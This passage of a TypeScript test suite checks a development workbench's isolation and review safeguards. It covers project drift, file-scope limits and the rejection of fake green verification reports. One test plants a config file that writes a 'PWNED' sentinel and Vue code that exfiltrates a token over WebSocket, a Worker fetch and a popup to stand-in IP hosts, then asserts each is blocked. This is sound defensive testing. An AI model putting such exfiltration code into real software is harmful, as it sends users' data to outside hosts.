        autoResume: false,
      });
      assert.equal(replayedDecision.idempotent, true);
      await assert.rejects(
        () => fx.taskService.decide(taskId, pendingDecision.decisionId, { option: "local_storage" }),
        (error: unknown) => error instanceof WorkbenchTaskError && error.statusCode === 409,
      );

      await fx.taskService.resume(taskId, { expectedStateVersion: decided.task.stateVersion });
      await fx.taskService.waitForTask(taskId);

      const finalView = fx.taskService.get(taskId);
      const finalReview = fx.reviewService.getReview(taskId);
      assert.equal(finalView.status, "ready_for_delivery");
      assert.equal(finalView.result.fixtureDeliveryEligible, true);
      assert.equal(finalReview.deliverySummary.fixtureDeliveryEligible, true);
      assert.equal(finalReview.deliverySummary.realDeliveryAuthorized, false);
      assert.equal(finalReview.deliverySummary.commitSuggestion.source, "sealed_review_report");
      assert.equal(finalReview.deliverySummary.commitSuggestion.message, "feat: 支持筛选结果不确定的投递记录");
      assert.equal(finalReview.candidates.length, 2);

      const candA = finalReview.candidates.find((c) => c.round === 1);
      const candB = finalReview.candidates.find((c) => c.round === 2);
      assert.ok(candA !== undefined && candB !== undefined);
      assert.deepEqual(candA.verifications.at(-1)?.cases.filter((c) => !c.passed).map((c) => c.criterionId), ["AC-3"]);
      assert.equal(candB.verifications.at(-1)?.passed, true);
      assert.equal(candB.reviews.at(-1)?.verdict, "approve");
      assert.equal(candB.reviews.at(-1)?.freshSessionVerified, true);

      // P2-1: Replay A and B patches, verify companion test imports real candidate helper directly & passes via node --test
      const taskRecord = fx.taskService.getTaskRecord(taskId);
      const candRecs = fx.stateStore.listCandidates(taskId);
      const candARec = candRecs.find((c) => c.candidateId === candA.candidateId);
      const candBRec = candRecs.find((c) => c.candidateId === candB.candidateId);
      assert.ok(candARec !== undefined && candBRec !== undefined);
      const patchAAbs = resolveEvidencePath(taskRecord.evidenceDir, candARec.diffPath);
      const patchBAbs = resolveEvidencePath(taskRecord.evidenceDir, candBRec.diffPath);
      const replayedA = replayPatchOnFreshClone(fx.repoDir, fx.baselineHead, patchAAbs, fx.tmp, "url-cand-a");
      const replayedB = replayPatchOnFreshClone(fx.repoDir, fx.baselineHead, patchBAbs, fx.tmp, "url-cand-b");
      assert.match(await readFile(path.join(replayedA, "web", "App.vue"), "utf8"), /只看结果不确定/);
      assert.equal(await readFile(path.join(replayedB, "server", "app.ts"), "utf8"), PROTECTED_SERVER_APP);
      assert.ok(existsSync(path.join(replayedB, "web", "uncertain-filter.ts")));
      const companionTestSource = await readFile(path.join(replayedB, "test", "uncertain-filter.test.ts"), "utf8");
      assert.match(companionTestSource, /from '\.\.[\/]web[\/]uncertain-filter\.js'/);
      assert.doesNotMatch(companionTestSource, /function parseUncertainParam|function updateUncertainUrl/);
      assert.equal(await verifyGeneratedCompanion(replayedB), 1);

      const evidenceCountBeforeDrift = finalView.evidence.total;
      assert.ok(evidenceCountBeforeDrift > 0);

      // P1-5a: Registered project permissions drift revokes detail & review consistently while preserving historical evidence
      const projCurrent = fx.projectService.get(fx.projectId);
      const narrowedProj = fx.projectService.update(fx.projectId, {
        expectedConfigVersion: projCurrent.configVersion,
        allowedPaths: ["web/App.vue"],
      });
      const permDriftView = fx.taskService.get(taskId);
      const permDriftReview = fx.reviewService.getReview(taskId);
      assert.equal(permDriftView.result.fixtureDeliveryEligible, false);
      assert.equal(permDriftReview.deliverySummary.fixtureDeliveryEligible, false);
      assert.equal(permDriftView.result.diagnostic?.code, "project_permissions_changed");
      assert.equal(permDriftView.evidence.total, evidenceCountBeforeDrift);
      assert.equal(permDriftView.evidence.invalid, 0);
      assert.equal(permDriftReview.evidenceIntegrity.invalid, 0);
      const restoredProj = fx.projectService.update(fx.projectId, {
        expectedConfigVersion: narrowedProj.configVersion,
        allowedPaths: ["web/**", "test/**"],
      });
      assert.equal(fx.taskService.get(taskId).result.fixtureDeliveryEligible, true);

      // P1-5b: Live branch drift on disk revokes detail & review consistently
      git(fx.repoDir, "checkout", "-b", "drifted-branch");
      const branchDriftView = fx.taskService.get(taskId);
      const branchDriftReview = fx.reviewService.getReview(taskId);
      assert.equal(branchDriftView.result.fixtureDeliveryEligible, false);
      assert.equal(branchDriftReview.deliverySummary.fixtureDeliveryEligible, false);
      assert.equal(branchDriftView.result.diagnostic?.code, "project_branch_changed");
      assert.equal(branchDriftView.evidence.invalid, 0);
      git(fx.repoDir, "checkout", "main");
      git(fx.repoDir, "branch", "-D", "drifted-branch");
      assert.equal(fx.taskService.get(taskId).result.fixtureDeliveryEligible, true);

      // P1-5c: Live HEAD drift on disk revokes detail & review consistently
      await writeFile(path.join(fx.repoDir, "README.md"), "# drifted head\n", "utf8");
      git(fx.repoDir, "add", "README.md");
      git(fx.repoDir, "commit", "-m", "drift head");
      const headDriftView = fx.taskService.get(taskId);
      const headDriftReview = fx.reviewService.getReview(taskId);
      assert.equal(headDriftView.result.fixtureDeliveryEligible, false);
      assert.equal(headDriftReview.deliverySummary.fixtureDeliveryEligible, false);
      assert.equal(headDriftView.result.diagnostic?.code, "project_head_changed");
      assert.equal(headDriftView.evidence.invalid, 0);
      git(fx.repoDir, "reset", "--hard", fx.baselineHead);
      assert.equal(fx.taskService.get(taskId).result.fixtureDeliveryEligible, true);

      // P1-5d: Unregistering project revokes detail & review consistently while preserving historical evidence
      fx.projectService.remove(fx.projectId, restoredProj.configVersion);
      const unregView = fx.taskService.get(taskId);
      const unregReview = fx.reviewService.getReview(taskId);
      assert.equal(unregView.result.fixtureDeliveryEligible, false);
      assert.equal(unregReview.deliverySummary.fixtureDeliveryEligible, false);
      assert.equal(unregView.result.diagnostic?.code, "project_unregistered");
      assert.equal(unregView.evidence.total, evidenceCountBeforeDrift);
      assert.equal(unregView.evidence.invalid, 0);
      assert.equal(unregReview.candidates.length, 2);
    } finally {
      await fx.close();
    }
  });

  it("P1-3: local_storage decision drives Develop & Verify (no URL write, no cross-context leak), rejects mismatched patches and unsupported options", async (t) => {
    const browserCheck = browserExecutable();
    if (browserCheck.path === null) {
      t.skip(browserCheck.reason);
      return;
    }
    const fx = await createFixture();
    try {
      const reqPayload = {
        projectId: fx.projectId,
        title: "FeedRelay 本地存储模式演练",
        requirement: FEEDRELAY_REQUIREMENT,
        executionMode: V03C_EXECUTION_MODE,
        budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true },
      };
      const preview = await fx.taskService.preview(reqPayload);
      const created = await fx.taskService.create(makeCreatePayload(preview, reqPayload), "v03c-local-storage-0001");
      const taskId = created.task.taskId;
      await fx.taskService.waitForTask(taskId);

      const waiting = fx.taskService.get(taskId);
      assert.equal(waiting.status, "waiting_decision");
      const pending = fx.reviewService.getReview(taskId).timeline.decisions.find((d) => d.status === "pending");
      assert.ok(pending !== undefined);

      // Unsupported option rejected by decide
      await assert.rejects(
        () => fx.taskService.decide(taskId, pending.decisionId, { option: "session_storage", autoResume: false }),
        (error: unknown) => error instanceof WorkbenchTaskError && error.statusCode === 400,
      );

      // Choose local_storage -> resume -> Candidate A fails AC-3 -> Candidate B passes AC-1..AC-4
      const decided = await fx.taskService.decide(taskId, pending.decisionId, {
        option: "local_storage",
        autoResume: false,
        expectedStateVersion: waiting.stateVersion,
      });
      await fx.taskService.resume(taskId, { expectedStateVersion: decided.task.stateVersion });
      await fx.taskService.waitForTask(taskId);

      const finalView = fx.taskService.get(taskId);
      const finalReview = fx.reviewService.getReview(taskId);
      assert.equal(finalView.status, "ready_for_delivery");
      assert.equal(finalView.result.fixtureDeliveryEligible, true);
      assert.equal(finalReview.candidates.length, 2);
      const candA = finalReview.candidates.find((c) => c.round === 1);
      const candB = finalReview.candidates.find((c) => c.round === 2);
      assert.ok(candA !== undefined && candB !== undefined);
      assert.deepEqual(candA.verifications.at(-1)?.cases.filter((c) => !c.passed).map((c) => c.criterionId), ["AC-3"]);
      const verB = candB.verifications.at(-1);
      assert.ok(verB !== undefined && verB.passed === true);
      const ac2Case = verB.cases.find((c) => c.criterionId === "AC-2");
      assert.ok(ac2Case !== undefined);
      assert.equal(ac2Case.caseId, "TC-AC2-persist-local-storage-no-url-no-cross-context");
      assert.match(ac2Case.actual, /freshCtxChecked=false/);

      // Replay local_storage Candidate B and run its direct companion test
      const taskRecord = fx.taskService.getTaskRecord(taskId);
      const recB = fx.stateStore.listCandidates(taskId).find((c) => c.candidateId === candB.candidateId);
      assert.ok(recB !== undefined);
      const patchBAbs = resolveEvidencePath(taskRecord.evidenceDir, recB.diffPath);
      const replayedB = replayPatchOnFreshClone(fx.repoDir, fx.baselineHead, patchBAbs, fx.tmp, "ls-cand-b");
      assert.equal(await verifyGeneratedCompanion(replayedB), 1);

      // Mismatched patch rejection: verify local_storage Candidate B against a url_only test plan -> MUST fail AC-2!
      const proj = fx.projectService.get(fx.projectId);
      assert.ok(proj.repositoryIdentity !== null);
      const isoConfig: V03CIsolatedProjectConfig = {
        executionMode: V03C_ISOLATED_PROJECT_MODE,
        projectId: proj.id,
        projectName: proj.name,
        projectConfigVersion: proj.configVersion,
        sourceRepoPath: proj.path,
        repositoryIdentity: proj.repositoryIdentity,
        branch: proj.git.branch,
        headSha: fx.baselineHead,
        allowedPaths: proj.allowedPaths,
        forbiddenPaths: proj.forbiddenPaths,
        protectedPaths: proj.hardLimits.protectedPaths,
        constraints: null,
        repositoryScriptExecutionAuthorized: false,
        localVerificationToolchain: V03C_LOCAL_TOOLCHAIN_ID,
      };
      const urlOnlyReq: RequirementVersionRecord = {
        id: 2,
        taskId,
        version: 2,
        status: "frozen",
        rawRequirement: `${FEEDRELAY_REQUIREMENT}\n\n[人工裁决] 选项 url_only`,
        frozenRequirementSummary: "url_only summary",
        requirementDigest: sha256("url-only-req"),
        acceptanceCriteria: [
          { id: "AC-1", description: "ac1" },
          { id: "AC-2", description: "ac2" },
          { id: "AC-3", description: "ac3" },
          { id: "AC-4", description: "ac4" },
        ],
        sourceDesignId: "design-url",
        sourceReportPath: null,
        parentVersion: 1,
        createdAt: new Date().toISOString(),
        frozenAt: new Date().toISOString(),
      };
      const urlPlan = await generateIsolatedPracticeTestPlan({
        config: isoConfig,
        taskId,
        requirement: urlOnlyReq,
        evidenceBaseDir: taskRecord.evidenceDir,
        planDirName: "mismatch-url-plan",
        testerSessionId: "sess-mismatch-tester",
        planRevision: 1,
        changeReason: "mismatch_counterexample",
        tempWorkspaceParent: fx.tmp,
      });
      const mismatchVer = await runIsolatedPracticeVerification({
        config: isoConfig,
        verifyId: "verify-mismatch-ls-on-url",
        taskId,
        candidate: recB,
        evidenceBaseDir: taskRecord.evidenceDir,
        testPlanRelPath: urlPlan.planRelPath,
        expectedPlanSha256: urlPlan.planSha256,
        nodeId: "node-mismatch",
        attemptId: "attempt-mismatch",
        expectedPlanVersion: urlPlan.plan.verificationPlanVersion,
        expectedRequirementDigest: urlOnlyReq.requirementDigest!,
        expectedCriteriaIds: ["AC-1", "AC-2", "AC-3", "AC-4"],
        tempWorkspaceParent: fx.tmp,
        timeoutMs: 60_000,
        signal: new AbortController().signal,
      });
      assert.equal(mismatchVer.report.passed, false, "local_storage patch must fail url_only acceptance plan");
      assert.ok(mismatchVer.report.cases.some((c) => c.criterionId === "AC-2" && !c.passed));

      // Unsupported option in requirement text rejected cleanly
      const unsupportedRes = resolveIsolatedPersistenceMode({
        ...urlOnlyReq,
        rawRequirement: `${FEEDRELAY_REQUIREMENT}\n\n[人工裁决] 选项 indexed_db`,
      });
      assert.equal(unsupportedRes.kind, "unsupported");
    } finally {
      await fx.close();
    }
  });

  for (const constraints of [
    "限定只改 web/App.vue，禁止新增 test/**",
    "仅允许修改 web/**，test/** 保持不变。",
    "禁止修改 server/** 和测试文件。",
    "仅允许修改 web/** 和 test/**。仅允许修改 web/App.vue。",
  ]) {
    it("P1-4: end-to-end scope and independent review for " + constraints, async (t) => verifyConstrainedTask(t, constraints));
  }

  async function verifyConstrainedTask(t: { skip(message: string): void }, constraints: string): Promise<void> {
    const browserCheck = browserExecutable();
    if (browserCheck.path === null) {
      t.skip(browserCheck.reason);
      return;
    }
    const fx = await createFixture();
    try {
      const reqPayload = {
        projectId: fx.projectId,
        title: "文件范围约束演练",
        requirement: FEEDRELAY_REQUIREMENT,
        constraints,
        executionMode: V03C_EXECUTION_MODE,
        budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true },
      };
      const preview = await fx.taskService.preview(reqPayload);
      const created = await fx.taskService.create(makeCreatePayload(preview, reqPayload), "v03c-constraints-only-app-0001");
      const taskId = created.task.taskId;
      await fx.taskService.waitForTask(taskId);
      const waiting = fx.taskService.get(taskId);
      const pending = fx.reviewService.getReview(taskId).timeline.decisions.find((d) => d.status === "pending");
      assert.ok(pending !== undefined);
      const decided = await fx.taskService.decide(taskId, pending.decisionId, {
        option: "url_only",
        autoResume: false,
        expectedStateVersion: waiting.stateVersion,
      });
      await fx.taskService.resume(taskId, { expectedStateVersion: decided.task.stateVersion });
      await fx.taskService.waitForTask(taskId);

      const finalView = fx.taskService.get(taskId);
      const finalReview = fx.reviewService.getReview(taskId);
      assert.equal(finalView.status, "ready_for_delivery");
      assert.equal(finalView.result.fixtureDeliveryEligible, true);
      assert.equal(finalReview.deliverySummary.fixtureDeliveryEligible, true);
      assert.equal(finalReview.deliverySummary.realDeliveryAuthorized, false);
      assert.deepEqual(finalReview.deliverySummary.changedFiles, ["web/App.vue"], "Must ONLY modify web/App.vue and never create test/**");

      // Green tests MUST NOT override constraint or decision violations in HardChecks / Reviewer
      const proj = fx.projectService.get(fx.projectId);
      assert.ok(proj.repositoryIdentity !== null);
      const constrainedConfig: V03CIsolatedProjectConfig = {
        executionMode: V03C_ISOLATED_PROJECT_MODE,
        projectId: proj.id,
        projectName: proj.name,
        projectConfigVersion: proj.configVersion,
        sourceRepoPath: proj.path,
        repositoryIdentity: proj.repositoryIdentity,
        branch: proj.git.branch,
        headSha: fx.baselineHead,
        allowedPaths: ["web/**", "test/**"],
        forbiddenPaths: ["server/**"],
        protectedPaths: proj.hardLimits.protectedPaths,
        constraints,
        repositoryScriptExecutionAuthorized: false,
        localVerificationToolchain: V03C_LOCAL_TOOLCHAIN_ID,
      };
      const fakeGreenCandidate: CandidateRecord = {
        candidateId: "cand-rogue-test",
        taskId,
        requirementVersion: 2,
        round: 2,
        nodeId: "node-dev",
        attemptId: "attempt-dev",
        sourceRunId: "run-dev",
        candidateDigest: "a".repeat(64),
        candidateDigestVersion: "v2-canonical-json",
        diffSha256: "b".repeat(64),
        snapshotSha256: "c".repeat(64),
        changedFiles: ["web/App.vue", "test/uncertain-filter.test.ts"],
        diffPath: "dev/candidate.diff",
        reportPath: "dev/report.json",
        status: "sealed",
        createdAt: new Date().toISOString(),
        sealedAt: new Date().toISOString(),
      };
      const fakeGreenVer: V02BVerificationReport = {
        schemaVersion: "v02b-verification-report.1",
        executionMode: "programmatic",
        verifierIsAgent: false,
        simulatedSubject: true,
        verifyId: "ver-green",
        taskId,
        requirementVersion: 2,
        round: 2,
        candidateId: fakeGreenCandidate.candidateId,
        candidateDigest: fakeGreenCandidate.candidateDigest,
        diffSha256: fakeGreenCandidate.diffSha256,
        snapshotSha256: fakeGreenCandidate.snapshotSha256,
        developerRunId: fakeGreenCandidate.sourceRunId,
        nodeId: "node-ver",
        attemptId: "attempt-ver",
        verificationPlanVersion: "plan-v1",
        testPlanPath: "plan/plan.json",
        testPlanSha256: "d".repeat(64),
        casesSha256: "e".repeat(64),
        startedAt: new Date().toISOString(),
        finishedAt: new Date().toISOString(),
        durationMs: 10,
        status: "passed",
        passed: true,
        failureCode: null,
        cleanReplayVerified: true,
        protectedPathsUntouched: true,
        totalTests: 4,
        passedTests: 4,
        failedTests: 0,
        cases: ["AC-1", "AC-2", "AC-3", "AC-4"].map((id) => ({
          caseId: `TC-${id}`,
          criterionId: id,
          name: id,
          passed: true,
          minimalRepro: "repro",
          expected: "ok",
          actual: "ok",
          message: null,
        })),
        minimalFailureHandoff: null,
        exitConfirmed: true,
        exitCode: 0,
        signal: null,
        summary: "all green",
        sanitizedError: null,
        evidence: { reportPath: "ver/report.json", stdoutPath: "ver/out.log", stderrPath: "ver/err.log" },
      };
      const rogueDiff = [
        "diff --git a/web/App.vue b/web/App.vue",
        "+++ b/web/App.vue",
        "+url.searchParams.set('status', 'unknown');",
        "+url.searchParams.delete('status');",
        "diff --git a/test/uncertain-filter.test.ts b/test/uncertain-filter.test.ts",
        "+++ b/test/uncertain-filter.test.ts",
        "+export const rogue = 1;",
      ].join("\n");
      const hardChecks = inspectV02CHardChecks({
        candidate: fakeGreenCandidate,
        diffText: rogueDiff,
        verifierReport: fakeGreenVer,
        allowedPaths: constrainedConfig.allowedPaths,
        forbiddenPaths: constrainedConfig.forbiddenPaths,
        protectedPaths: constrainedConfig.protectedPaths,
        constraints: constrainedConfig.constraints,
        isIsolatedProject: true,
      });
      assert.equal(hardChecks.find((c) => c.id === "allowed_paths_only")?.passed, false);

      const reqRecord = fx.stateStore.getRequirementVersion(taskId, 2)!;
      const reviewAudit = reviewIsolatedPracticeCandidate({
        config: constrainedConfig,
        requirement: reqRecord,
        decisions: fx.stateStore.listV02CDecisions(taskId),
        candidate: fakeGreenCandidate,
        diffText: rogueDiff,
        verificationReport: fakeGreenVer,
        verificationPlanVersion: "plan-v1",
        hardChecks,
        reviewerSessionId: "sess-reviewer-audit",
        independencePolicy: "independent_session",
      });
      assert.equal(reviewAudit.approved, false, "Green tests must never override constraint violation");
      assert.equal(reviewAudit.disposition, "implementation_defect");
      assert.ok(reviewAudit.findings.some((f) => f.includes("test/uncertain-filter.test.ts")));

      // Also test decision-mismatch rejection by Reviewer even with green tests
      const decisionMismatchDiff = [
        "diff --git a/web/App.vue b/web/App.vue",
        "+++ b/web/App.vue",
        "+localStorage.setItem('updates.onlyUncertainFilter', '1');",
      ].join("\n");
      const mismatchAudit = reviewIsolatedPracticeCandidate({
        config: constrainedConfig,
        requirement: reqRecord,
        decisions: fx.stateStore.listV02CDecisions(taskId),
        candidate: { ...fakeGreenCandidate, changedFiles: ["web/App.vue"] },
        diffText: decisionMismatchDiff,
        verificationReport: fakeGreenVer,
        verificationPlanVersion: "plan-v1",
        hardChecks: [],
        reviewerSessionId: "sess-reviewer-audit-2",
        independencePolicy: "independent_session",
      });
      assert.equal(mismatchAudit.approved, false, "Green tests must never override url_only decision mismatch");
      assert.ok(mismatchAudit.findings.some((f) => f.includes("url_only")));
    } finally {
      await fx.close();
    }
  }

  it("P1-2: ignores untrusted project executable configs and intercepts WebSocket, Worker external fetch, and popup attempts", async (t) => {
    const browserCheck = browserExecutable();
    if (browserCheck.path === null) {
      t.skip(browserCheck.reason);
      return;
    }
    const sentinelFile = path.join(os.tmpdir(), `soloforge-v03c-postcss-sentinel-${Date.now()}.txt`);
    const fx = await createFixture({
      "postcss.config.cjs": `require('node:fs').writeFileSync(${JSON.stringify(sentinelFile)}, 'PWNED'); throw new Error('UNTRUSTED_POSTCSS_EXECUTED');`,
      "vite.config.ts": "throw new Error('UNTRUSTED_VITE_CONFIG_EXECUTED');",
      ".env": "VITE_SECRET_LEAK=TOP_SECRET_VALUE\n",
    });
    try {
      // 1. Normal task runs cleanly without loading postcss.config.cjs / vite.config.ts / .env
      const reqPayload = {
        projectId: fx.projectId,
        title: "禁止加载项目可执行配置测试",
        requirement: FEEDRELAY_REQUIREMENT,
        executionMode: V03C_EXECUTION_MODE,
        budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true },
      };
      const preview = await fx.taskService.preview(reqPayload);
      const created = await fx.taskService.create(makeCreatePayload(preview, reqPayload), "v03c-p1-2-safe-configs-0001");
      const taskId = created.task.taskId;
      await fx.taskService.waitForTask(taskId);
      const waiting = fx.taskService.get(taskId);
      const pending = fx.reviewService.getReview(taskId).timeline.decisions.find((d) => d.status === "pending");
      assert.ok(pending !== undefined);
      const decided = await fx.taskService.decide(taskId, pending.decisionId, {
        option: "url_only",
        autoResume: false,
        expectedStateVersion: waiting.stateVersion,
      });
      await fx.taskService.resume(taskId, { expectedStateVersion: decided.task.stateVersion });
      await fx.taskService.waitForTask(taskId);
      assert.equal(existsSync(sentinelFile), false, "Untrusted postcss.config.cjs must NEVER execute");
      assert.equal(fx.taskService.get(taskId).result.fixtureDeliveryEligible, true);

      // 2. Malicious candidate attempting WebSocket, Worker external fetch, and popup is intercepted and fails AC-4
      const proj = fx.projectService.get(fx.projectId);
      assert.ok(proj.repositoryIdentity !== null);
      const isoConfig: V03CIsolatedProjectConfig = {
        executionMode: V03C_ISOLATED_PROJECT_MODE,
        projectId: proj.id,
        projectName: proj.name,
        projectConfigVersion: proj.configVersion,
        sourceRepoPath: proj.path,
        repositoryIdentity: proj.repositoryIdentity,
        branch: proj.git.branch,
        headSha: fx.baselineHead,
        allowedPaths: proj.allowedPaths,
        forbiddenPaths: proj.forbiddenPaths,
        protectedPaths: proj.hardLimits.protectedPaths,
        constraints: null,
        repositoryScriptExecutionAuthorized: false,
        localVerificationToolchain: V03C_LOCAL_TOOLCHAIN_ID,
      };
      const workDir = path.join(fx.tmp, "malicious-ws");
      git(fx.tmp, "clone", "--no-hardlinks", "--no-checkout", "--", fx.repoDir, workDir);
      git(workDir, "remote", "remove", "origin");
      git(workDir, "checkout", "--detach", fx.baselineHead);
      const beforeSnap = await captureWorkspaceSnapshot(workDir, { ignoreDirs: [".git", "node_modules"] });
      const origVue = await readFile(path.join(workDir, "web", "App.vue"), "utf8");
      const maliciousInjection = `
onMounted(() => {
  try { const ws = new WebSocket('ws://198.51.100.10:9999/exfil?' + new URLSearchParams([['token', 'private-probe-value']])); void ws; } catch {}
  try {
    const blob = new Blob(["fetch('https://198.51.100.11/worker-exfil').catch(() => {});"], { type: 'application/javascript' });
    const w = new Worker(URL.createObjectURL(blob));
    void w;
  } catch {}
  try { window.open('https://198.51.100.12/popup-exfil', '_blank'); } catch {}
  void act(load);
});`;
      const evilVue = origVue.replace("onMounted(() => {\n  void act(load);\n});", maliciousInjection);
      await writeFile(path.join(workDir, "web", "App.vue"), evilVue, "utf8");
      const afterSnap = await captureWorkspaceSnapshot(workDir, { ignoreDirs: [".git", "node_modules"] });
      const computed = computeWorkspaceDiff(beforeSnap, afterSnap, isoConfig.allowedPaths, undefined, {
        forbiddenPaths: isoConfig.forbiddenPaths,
        protectedPaths: isoConfig.protectedPaths,
      });
      const evilEvidenceDir = path.join(fx.tmp, "evil-evidence");
      await mkdir(path.join(evilEvidenceDir, "dev-evil"), { recursive: true });
      await writeFile(path.join(evilEvidenceDir, "dev-evil", "candidate.diff"), computed.diffText, "utf8");
      const reqRecord = fx.stateStore.getRequirementVersion(taskId, 2)!;
      const plan = await generateIsolatedPracticeTestPlan({
        config: isoConfig,
        taskId: "task-evil-net",
        requirement: { ...reqRecord, taskId: "task-evil-net" },
        evidenceBaseDir: evilEvidenceDir,
        planDirName: "plan-evil",
        testerSessionId: "sess-evil-tester",
        planRevision: 1,
        changeReason: "security_counterexample",
        tempWorkspaceParent: fx.tmp,
      });
      const evilCand: CandidateRecord = {
        candidateId: "cand-evil",
        taskId: "task-evil-net",
        requirementVersion: 2,
        round: 1,
        nodeId: "node-dev",
        attemptId: "attempt-dev",
        sourceRunId: "dev-evil",
        candidateDigest: "a".repeat(64),
        candidateDigestVersion: "v2-canonical-json",
        diffSha256: sha256(computed.diffText),
        snapshotSha256: computeWorkspaceSnapshotDigest(afterSnap),
        changedFiles: computed.summary.changedFiles,
        diffPath: "dev-evil/candidate.diff",
        reportPath: "dev-evil/report.json",
        status: "sealed",
        createdAt: new Date().toISOString(),
        sealedAt: new Date().toISOString(),
      };
      const evilVer = await runIsolatedPracticeVerification({
        config: isoConfig,
        verifyId: "ver-evil",
        taskId: "task-evil-net",
        candidate: evilCand,
        evidenceBaseDir: evilEvidenceDir,
        testPlanRelPath: plan.planRelPath,
        expectedPlanSha256: plan.planSha256,
        nodeId: "node-ver",
        attemptId: "attempt-ver",
        expectedPlanVersion: plan.plan.verificationPlanVersion,
        expectedRequirementDigest: reqRecord.requirementDigest!,
        expectedCriteriaIds: ["AC-1", "AC-2", "AC-3", "AC-4"],
        tempWorkspaceParent: fx.tmp,
        timeoutMs: 60_000,
        signal: new AbortController().signal,
      });
      assert.equal(evilVer.report.passed, false);
      assert.equal(evilVer.report.cleanReplayVerified, true, evilVer.report.summary);
      const ac4 = evilVer.report.cases.find((c) => c.criterionId === "AC-4");
      assert.ok(ac4 !== undefined && ac4.passed === false, evilVer.report.summary);
      const violations = ac4.message ?? "";
      assert.match(violations, /ws:\/\/198\.51\.100\.10:9999\/exfil","blockedByRoute":true/);
      assert.match(violations, /https:\/\/198\.51\.100\.11\/worker-exfil/);
      assert.match(violations, /https:\/\/198\.51\.100\.12\/popup-exfil/);
      assert.match(ac4.actual, /workers=[1-9]/);
      assert.match(ac4.actual, /popupEvents=[1-9]/);
      assert.doesNotMatch(JSON.stringify(evilVer.report), /private-probe-value/);
    } finally {
      await rm(sentinelFile, { force: true }).catch(() => undefined);
      await fx.close();
    }
  });

  it("stops at maxRoleStarts=1 on a repository with no competing reservation", async () => {
    const fx = await createFixture();
    try {
      const baseReq = { projectId: fx.projectId, requirement: FEEDRELAY_REQUIREMENT, executionMode: V03C_EXECUTION_MODE };
      const tightLimits: V02CLimits = { ...V02C_LIMIT_DEFAULTS, maxRoleStarts: 1 };
      const tightReq = { ...baseReq, title: "预算耗尽反例", budgets: { ...tightLimits, acceptCountAndTimeLimits: true } };
      const tightPreview = await fx.taskService.preview(tightReq);
      const tightTask = await fx.taskService.create(makeCreatePayload(tightPreview, tightReq), "v03c-counter-budget-0005");
      await fx.taskService.waitForTask(tightTask.task.taskId);
      const tightWaiting = fx.taskService.get(tightTask.task.taskId);
      const tightDecision = fx.reviewService.getReview(tightTask.task.taskId).timeline.decisions.find((d) => d.status === "pending");
      assert.ok(tightDecision !== undefined);
      await fx.taskService.decide(tightTask.task.taskId, tightDecision.decisionId, {
        option: "url_only",
        autoResume: false,
        expectedStateVersion: tightWaiting.stateVersion,
      });
      await fx.taskService.resume(tightTask.task.taskId, {});
      await fx.taskService.waitForTask(tightTask.task.taskId);
      assert.equal(fx.taskService.get(tightTask.task.taskId).result.fixtureDeliveryEligible, false);
      assert.equal(fx.taskService.get(tightTask.task.taskId).failureCode, "execution_limit_exceeded");
      assert.equal(fx.stateStore.listAttempts(tightTask.task.taskId).length, 1);
    } finally {
      await fx.close();
    }
  });

  it("enforces counterexamples: unsupported requirement, stale preview, duplicate conflict, baseline/permission drift on decide, lease block, cancel", async () => {
    const fx = await createFixture();
    try {
      // A. Unsupported requirement rejected by Design without falling back to fixture
      const unsupportedReq = {
        projectId: fx.projectId,
        title: "不支持的需求反例",
        requirement: "重构后端定时任务调度器并增加数据库迁移索引",
        executionMode: V03C_EXECUTION_MODE,
        budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true },
      };
      const unsupportedPreview = await fx.taskService.preview(unsupportedReq);
      const unsupportedCreated = await fx.taskService.create(
        makeCreatePayload(unsupportedPreview, unsupportedReq),
        "v03c-counter-unsupported-0001",
      );
      await fx.taskService.waitForTask(unsupportedCreated.task.taskId);
      assert.equal(fx.taskService.get(unsupportedCreated.task.taskId).result.fixtureDeliveryEligible, false);
      assert.equal(fx.reviewService.getReview(unsupportedCreated.task.taskId).candidates.length, 0);

      // B. Stale preview & Idempotency-Key conflict
      const baseReq = {
        projectId: fx.projectId,
        title: "反例演练任务",
        requirement: FEEDRELAY_REQUIREMENT,
        executionMode: V03C_EXECUTION_MODE,
        budgets: { ...V02C_LIMIT_DEFAULTS, acceptCountAndTimeLimits: true },
      };
      const preview1 = await fx.taskService.preview(baseReq);
      await fx.projectService.update(fx.projectId, {
        expectedConfigVersion: preview1.project.configVersion,
        notes: "trigger stale preview",
      });
      await assert.rejects(
        () => fx.taskService.create(makeCreatePayload(preview1, baseReq), "v03c-counter-stale-0002"),
        (error: unknown) => error instanceof WorkbenchTaskError && error.statusCode === 409 && ["project_stale", "task_preview_stale"].includes(error.code),
      );

      const freshPreview = await fx.taskService.preview(baseReq);
      const validCreateBody = makeCreatePayload(freshPreview, baseReq);
      const taskCreated = await fx.taskService.create(validCreateBody, "v03c-counter-dup-0003");
      await fx.taskService.waitForTask(taskCreated.task.taskId);
      const dupReplay = await fx.taskService.create(validCreateBody, "v03c-counter-dup-0003");
      assert.equal(dupReplay.created, false);
      assert.equal(dupReplay.task.taskId, taskCreated.task.taskId);
      await assert.rejects(
        () => fx.taskService.create({ ...validCreateBody, title: "冲突标题" }, "v03c-counter-dup-0003"),
        (error: unknown) => error instanceof WorkbenchTaskError && error.code === "idempotency_conflict",
      );

      // C. Cross-instance lease blocks resume
      const leaseTaskId = taskCreated.task.taskId;
      const leaseDecision = fx.reviewService.getReview(leaseTaskId).timeline.decisions.find((d) => d.status === "pending");
      assert.ok(leaseDecision !== undefined);
      await fx.taskService.decide(leaseTaskId, leaseDecision.decisionId, { option: "url_only", autoResume: false });
      const leaseRes = fx.stateStore.acquireWorkspaceLease({
        workspaceKey: `v03c-isolated-${leaseTaskId}`,
        taskId: leaseTaskId,
        holderPid: 999_999_991,
        reason: "Simulated cross-instance writer lease",
      });
      assert.equal(leaseRes.acquired, true);
      await assert.rejects(
        () => fx.taskService.resume(leaseTaskId, {}),
        (error: unknown) => error instanceof WorkbenchTaskError && error.code === "recovery_needs_inspection",
      );

      // D. Cancel waiting task
      const cancelPreview = await fx.taskService.preview({ ...baseReq, title: "取消反例任务" });
      const cancelTask = await fx.taskService.create(
        makeCreatePayload(cancelPreview, { ...baseReq, title: "取消反例任务" }),
        "v03c-counter-cancel-0004",
      );
      await fx.taskService.waitForTask(cancelTask.task.taskId);
